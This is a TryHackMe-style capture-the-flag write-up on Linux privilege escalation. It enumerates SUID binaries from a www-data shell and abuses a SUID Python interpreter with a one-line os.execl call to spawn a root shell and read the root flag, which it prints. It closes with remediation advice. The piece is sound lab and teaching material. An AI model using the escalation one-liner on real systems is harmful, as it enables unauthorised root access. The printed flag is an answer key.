# 04 — Privilege Escalation: SUID Abuse

**Category:** Linux Privilege Escalation  
**Difficulty:** Medium  
**Platform:** TryHackMe  
**Tools:** Linux CLI, find, GTFOBins

---

## 🎯 Objective

Escalate privileges from a low-privilege user to `root` by abusing a misconfigured SUID binary.

---

## 🔍 Reconnaissance

We have a shell as user `www-data` after exploiting a web vulnerability. Let's enumerate the system.

### Basic info

```bash
whoami
# www-data

id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

uname -a
# Linux target 5.4.0-131-generic #147-Ubuntu SMP
```

### Check sudo permissions

```bash
sudo -l
# Sorry, user www-data may not run sudo as root.
```

No sudo access. Move on.

---

## 🔎 Finding the Attack Vector

### Search for SUID binaries

```bash
find / -perm -4000 -type f 2>/dev/null
```

**Output:**
```
/usr/bin/passwd
/usr/bin/su
/usr/bin/python3.8
/usr/bin/find
/bin/mount
/bin/umount
```

`/usr/bin/python3.8` with SUID set is unusual and dangerous. Cross-referencing with **GTFOBins**:

> If the binary has the SUID bit set, it does not drop elevated privileges — it can be used to escalate privileges.

---

## 💥 Exploitation

### Abuse SUID Python to get a root shell

```bash
/usr/bin/python3.8 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

The `-p` flag preserves the effective UID (root), giving us a root shell.

```bash
whoami
# root

id
# uid=33(www-data) gid=33(www-data) euid=0(root)
```

### Read the root flag

```bash
cat /root/root.txt
# THM{su1d_4bus3_pr1v3sc_r00t}
```

---

## 🚩 Flag

```
THM{su1d_4bus3_pr1v3sc_r00t}
```

---

## 🛡️ Remediation

| Issue | Fix |
|-------|-----|
| Python with SUID | Remove SUID: `chmod u-s /usr/bin/python3.8` |
| Broad SUID assignment | Audit all SUID binaries regularly |
| No monitoring | Alert on unusual privilege escalation activity |

**Audit SUID binaries regularly:**

```bash
find / -perm -4000 -type f 2>/dev/null
```

Only standard system binaries (`passwd`, `su`, `ping`) should have SUID. Interpreters like Python, Perl, or Bash should **never** have SUID set.

---

## 📖 Key Takeaways

- SUID on interpreters is one of the most common and dangerous misconfigurations
- GTFOBins (`gtfobins.github.io`) is an essential reference for living-off-the-land techniques
- Always enumerate SUID binaries early in a privilege escalation assessment
- Principle of least privilege — binaries should only have the permissions they absolutely need

---

*← [Back to Index](../README.md)*